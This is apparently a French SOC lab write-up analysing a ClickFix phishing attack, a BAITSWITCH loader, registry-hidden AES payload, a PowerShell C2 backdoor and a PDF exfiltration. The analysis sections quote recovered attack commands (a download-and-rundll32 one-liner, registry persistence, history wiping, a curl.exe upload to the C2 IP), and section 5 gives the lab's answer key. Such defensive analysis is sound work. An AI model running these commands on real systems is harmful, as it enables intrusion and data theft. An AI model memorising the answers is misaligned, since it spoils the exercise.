---
layout: single
header:
  overlay_image: /assets/images/banner-026.jpg
  overlay_filter: 0.6
toc: true
toc_depth: 6
toc_label: Table of Contents
title: "Investigation SOC — Lab ColdRiver : phishing ClickFix, loader BAITSWITCH et exfiltration via PowerShell C2"
date: 2026-12-19
categories: [SOC, DFIR]
tags: [dfir, soc, phishing, clickfix, baitswitch, powershell, aes, registry, c2, exfiltration, mitre-attck, splunk, t1566, t1204, t1547, t1112, t1071, t1082, t1083, t1041, t1070]
---

**Analyste SOC** · Machine analysée : `WS.shanon.org` · Compte compromis : `SHANON\Administrator`  
**Événements du :** 19/12/2026 · **Niveau :** Intermediate

---

## 1. Résumé

Un e-mail de phishing sans pièce jointe (« *The Financial Plan* ») a visé `sara.noya@shanon.org`. Il renvoie vers une page piégée, `edit.html`, hébergée sur `13.61.177.56`. La page fait exécuter à la victime une commande **ClickFix** qui télécharge `Machinerie.dll`, un loader de la famille **BAITSWITCH**, puis l'exécute avec `rundll32`.

Le loader installe une persistance, cache une charge chiffrée en **AES** dans le Registre et lance une porte dérobée PowerShell qui contacte un second serveur, `13.60.202.245`. L'attaquant y effectue une reconnaissance, cherche des documents, puis exfiltre le PDF `SHANON_2025_Annual_Strategic_and_Financial_Report.pdf` avec `curl.exe`.

---

## 2. Chaîne d'attaque et liens entre les étapes

| # | Étape | Preuve principale | Ce qui relie à l'étape suivante |
|---|---|---|---|
| 1 | Phishing (T1566.002) | Journal de suivi Exchange | L'IP `13.61.177.56` envoie le mail et héberge la page piégée |
| 2 | Page piégée `edit.html` | Historique du navigateur | La page fait copier une commande qui télécharge la DLL depuis la même IP |
| 3 | Exécution du loader (T1204.004, T1218.011) | PowerShell 800 / 4104, 20:05:41 | La DLL lance le script de persistance et télécharge la porte dérobée |
| 4 | Persistance et Registre (T1547.001, T1112) | PowerShell 4104 / 4103, 20:05:42–20:05:52 | La clé AES est reconstituée, la charge est déchiffrée puis exécutée |
| 5 | Porte dérobée et C2 (T1071.001) | 4103, 20:05:50–20:06:53 | Le C2 `13.60.202.245` envoie des ordres chiffrés (XOR 0x5A) |
| 6 | Reconnaissance (T1082, T1033, T1016) | 4103, 20:07:53 | Le résultat est envoyé au C2 |
| 7 | Découverte de fichiers (T1083) | 4104, 20:08:26 | Le chemin du PDF est repéré |
| 8 | Exfiltration (T1041) | 4103, 20:15:58 | Envoi vers le C2 : *« File uploaded successfully. »* |

> **À noter :** les métadonnées Exchange portent la date du 13/11/2025, alors que l'exécution du loader date du 19/12/2026. L'horloge du lab est probablement décalée. L'ordre logique des étapes reste cohérent.

---

## 3. Analyse détaillée

### 3.1 Phishing (Q2)

**Source :** journal de suivi des messages Exchange, événements `RECEIVE` puis `DELIVER`.

```
Récepteur        : sara.noya@shanon.org
Expéditeur affiché : zack.nagi@shanon.org
Objet            : The Financial Plan
IP source        : 13.61.177.56 (FromEntity=Internet)
Pièces jointes   : 0 (AttachCount=0)
```

> Le message vient d'Internet mais prétend venir d'un collègue interne — **l'expéditeur est usurpé**. L'absence de pièce jointe indique un lien dans le corps du mail. La cible est le destinataire, `sara.noya@shanon.org`.

---

### 3.2 Page piégée — ClickFix (Q1, Q3, Q4)

**Commande d'extraction des URL de l'historique des navigateurs (lecture seule) :**

```powershell
Get-ChildItem C:\Users\*\AppData\Local\Microsoft\Edge\"User Data\"*\History | ForEach-Object { Select-String -Path $_.FullName -Pattern 'https?://[\w\-.:]+[\w\-./?=&%]*' -AllMatches }
```

**Sortie pertinente :**

```
http://13.61.177.56/edit.html
http://13.61.177.56:8000/edit.html
```

> La victime a visité `edit.html` sur la même IP que l'expéditeur du mail. Le lien du mail redirige donc vers cette page, qui utilise la technique **ClickFix** : l'utilisateur copie puis colle lui-même une commande (T1204.004).

---

### 3.3 Exécution du loader (Q5, Q6, Q7)

**Source :** Splunk, journaux PowerShell 800 et 4104 à 20:05:41.

```spl
index=* rundll32 (".dll," OR "\\") host="ip-176-16-43-2"
```

**Sortie (champ `HostApplication`) :**

```
powershell curl -o $env:TEMP\Machinerie.dll http://13.61.177.56:8000/Machinerie.dll; rundll32 $env:TEMP\Machinerie.dll,RunBaitSwitchExport
```

**Commande transmise à la victime (Q5)** — reconstituée à partir de la longueur attendue par la plateforme :

```cmd
cmd /c start /min powershell "curl -o $env:TEMP\Machinerie.dll http://13.61.177.56:8000/Machinerie.dll; rundll32 $env:TEMP\Machinerie.dll,RunBaitSwitchExport"
```

**Hash du dropper (Q6)** — calculé en lecture seule sur la machine :

```powershell
Get-ChildItem C:\Users\*\AppData\Local\Temp\Machinerie.dll -Force | Get-FileHash -Algorithm SHA256 | Format-List
```

```
885FFF894121D75DC1A71094DD43858A85C7CC247910658270AAA549DDF12ED0
```

> **Q7** (nombre de requêtes HTTP du loader) : la valeur **5** vient du rapport public de Zscaler sur BAITSWITCH. Elle n'a pas été recomptée dans les logs du lab.

---

### 3.4 Persistance et stockage dans le Registre (Q8, Q9, Q10, Q11)

**À 20:05:42**, un événement 4104 montre la persistance par script de connexion :

```powershell
reg add HKCU\Environment /v UserInitMprLogonScript /t REG_SZ /d "powershell -WindowStyle Hidden -ep bypass %APPDATA%\Microsoft\Windows\Hjkdzp.ps1" /f
```

**À 20:05:50**, le script `Hjkdzp2.ps1` télécharge la charge chiffrée et l'écrit dans le Registre :

```powershell
Invoke-WebRequest -Uri "http://13.60.202.245/Zxdf" -UseBasicParsing
```

```
HKCU:\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\CLSID\{53121F47-8C52-44A7-89A5-5595BB2B32BE}\DefaultIcon
  EnthusiastMode = charge AES en Base64 (binaire)
  QatItems       = yuClT3Iwhv9SERwcmKipg=
```

**Assemblage de la clé AES (Q10)** — dans le même script :

```powershell
$a.Key = [Convert]::FromBase64String("pT4vKjZmQd7sLnBfX2rGhY" + $k)
```

**Clé complète :**

```
pT4vKjZmQd7sLnBfX2rGhYyuClT3Iwhv9SERwcmKipg=
```

> 44 caractères Base64 = 32 octets → **AES-256**.

**À 20:05:52**, la porte dérobée s'écrit aussi dans le dossier de démarrage, renforçant la persistance (T1547.001, réponse Q11) :

```
C:\Users\Administrator.SHANON\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\sysupdate.ps1
```

> **Q9** : la technique est **T1112 (Modify Registry)** — le malware écrit ses données dans le Registre.

---

### 3.5 Commande et contrôle

La porte dérobée tourne dans un job nommé **`WindowsUpdate`** et interroge le C2 toutes les 30 secondes.

| Rôle | URL |
|---|---|
| Réception des ordres | `http://13.60.202.245/KZouoRc` |
| Envoi des résultats (POST) | `http://13.60.202.245/EPAWl` |
| Confirmation | `http://13.60.202.245/VUkXugsYgu` |

> Les ordres sont reçus en Base64, puis déchiffrés par un **XOR avec `0x5A`**. Le préfixe `1::` télécharge un exécutable, `2::` lance une commande avec `cmd.exe /c`, `3::` exécute du PowerShell avec `IEX`.

---

### 3.6 Effacement de traces

**À 20:05:59**, l'événement 4104 enregistre la suppression de l'historique de la boîte de dialogue *Exécuter* :

```powershell
reg delete HKEY_CURRENT_USER\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\RunMRU /f
```

> Cela explique que la commande ClickFix ne soit plus visible dans `RunMRU` (**T1070.003**).

---

### 3.7 Reconnaissance (20:07:53)

Splunk affiche des valeurs numériques liées à `ForEach-Object { $_ -bxor 0x5A }`. Décodage :

```powershell
-join ((45,50,53,59,55,51) | ForEach-Object { [char]($_ -bxor 0x5A) })
```

**Sortie du test :** `whoami`

Appliqué à toute la série, le décodage donne la commande de reconnaissance (**T1082, T1033, T1016**) :

```cmd
whoami /all & ipconfig /all & systeminfo & net share & net user & netstat -ano & arp -a
```

---

### 3.8 Découverte de fichiers (20:08:26)

Un bloc 4104 énumère `Documents`, `Downloads`, `Desktop` et `OneDrive` pour les extensions `.pdf`, `.doc`, `.xls`, `.txt`, `.zip`, `.rar` et `.7z`. Il renvoie le chemin, la taille et la date de modification de chaque fichier (**T1083**). C'est l'étape qui désigne le document à voler.

---

### 3.9 Exfiltration (Q12)

**À 20:15:58**, un événement 4103 contient une série numérique XOR `0x5A`. Une fois décodée, elle donne la commande exacte :

```bash
curl.exe -F "file=@C:\IMPORTANT\SHANON_2025_Annual_Strategic_and_Financial_Report.pdf" http://13.60.202.245:8000/
```

**Preuve de réussite** — POST vers `http://13.60.202.245/EPAWl` renvoyant la sortie de la commande :

```
STDOUT:
File uploaded successfully.

STDERR:
  % Total ...
```

> Le bloc STDERR est la progression habituelle de `curl`, ce qui confirme l'envoi du fichier (**T1041**).

---

## 4. Liens entre les infrastructures

| IP | Rôle | Étapes |
|---|---|---|
| `13.61.177.56` | Phishing et livraison | Envoi du mail, page `edit.html`, `Machinerie.dll` |
| `13.60.202.245` | C2 et exfiltration | `Zxdf`, `KZouoRc`, `EPAWl`, `VUkXugsYgu`, port 8000 pour l'upload |

> La première IP sert à l'accès initial. La seconde prend le relais pour le contrôle et l'exfiltration. **Les deux sont à bloquer.**

---

## 5. Récapitulatif des réponses

| Q | Réponse |
|---|---|
| 1 | T1566.002 (*) |
| 2 | `sara.noya@shanon.org` |
| 3 | `http://13.61.177.56:8000/edit.html` ou la même URL sans le port (*) |
| 4 | T1204.004 |
| 5 | `cmd /c start /min powershell "curl -o ... RunBaitSwitchExport"` (*) |
| 6 | `885FFF894121D75DC1A71094DD43858A85C7CC247910658270AAA549DDF12ED0` |
| 7 | 5 (*) |
| 8 | `HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\CLSID\{53121F47-8C52-44A7-89A5-5595BB2B32BE}\DefaultIcon` |
| 9 | T1112 |
| 10 | `pT4vKjZmQd7sLnBfX2rGhYyuClT3Iwhv9SERwcmKipg=` |
| 11 | T1547.001 |
| 12 | `curl.exe -F "file=@C:\IMPORTANT\SHANON_2025_Annual_Strategic_and_Financial_Report.pdf" http://13.60.202.245:8000/` |

> **(\*)** Réponse déduite des rapports publics ou d'une reconstitution. À rapprocher du résultat affiché par la plateforme.

---

## 6. Indicateurs de compromission (IOC)

| Type | Valeur |
|---|---|
| IP | `13.61.177.56` (livraison), `13.60.202.245` (C2) |
| URL | `/edit.html`, `/Machinerie.dll` (port 8000), `/Zxdf`, `/KZouoRc`, `/EPAWl`, `/VUkXugsYgu` |
| Fichiers | `%TEMP%\Machinerie.dll`, `%TEMP%\Hjkdzp2.ps1`, `%APPDATA%\Microsoft\Windows\Hjkdzp.ps1`, `Startup\sysupdate.ps1` |
| SHA256 | `885FFF894121D75DC1A71094DD43858A85C7CC247910658270AAA549DDF12ED0` |
| Registre | `HKCU\Environment\UserInitMprLogonScript`, `CLSID {53121F47-8C52-44A7-89A5-5595BB2B32BE}\DefaultIcon` |
| Job | `WindowsUpdate` |
| Document volé | `SHANON_2025_Annual_Strategic_and_Financial_Report.pdf` |

---

## 7. Recommandations

| # | Mesure |
|---|---|
| 1 | Isoler `WS.shanon.org` et bloquer les deux IP au pare-feu et au proxy |
| 2 | Supprimer la valeur `UserInitMprLogonScript`, la clé CLSID, `sysupdate.ps1` et `Hjkdzp.ps1` |
| 3 | Réinitialiser le mot de passe du compte `Administrator` et de la boîte de Sara Noya |
| 4 | Traiter l'incident comme une fuite de données : le PDF volé est un rapport stratégique et financier |
| 5 | **Détection** : alerter sur `rundll32` lancé depuis PowerShell, sur les écritures dans `...\Explorer\CLSID\*\DefaultIcon`, sur `UserInitMprLogonScript` et sur `curl.exe -F` vers une IP externe |
| 6 | **Sensibilisation** : former les utilisateurs au ClickFix, qui consiste à coller une commande dans `Win+R` |

---

## Mapping MITRE ATT&CK

| Technique | ID | Étape |
|---|---|---|
| Phishing: Spearphishing Link | T1566.002 | Accès initial |
| User Execution: Malicious Copy and Paste | T1204.004 | Exécution via ClickFix |
| System Binary Proxy Execution: Rundll32 | T1218.011 | Lancement du loader |
| Registry Run Keys / Startup Folder | T1547.001 | Persistance (Startup + logon script) |
| Modify Registry | T1112 | Stockage de la charge AES dans le Registre |
| Application Layer Protocol: Web Protocols | T1071.001 | Communication C2 sur HTTP |
| System Information Discovery | T1082 | Reconnaissance (`systeminfo`) |
| System Owner/User Discovery | T1033 | Reconnaissance (`whoami`, `net user`) |
| System Network Configuration Discovery | T1016 | Reconnaissance (`ipconfig`, `arp -a`) |
| File and Directory Discovery | T1083 | Recherche de documents |
| Exfiltration Over C2 Channel | T1041 | Envoi du PDF via `curl.exe` |
| Indicator Removal: Clear Command History | T1070.003 | Suppression de `RunMRU` |
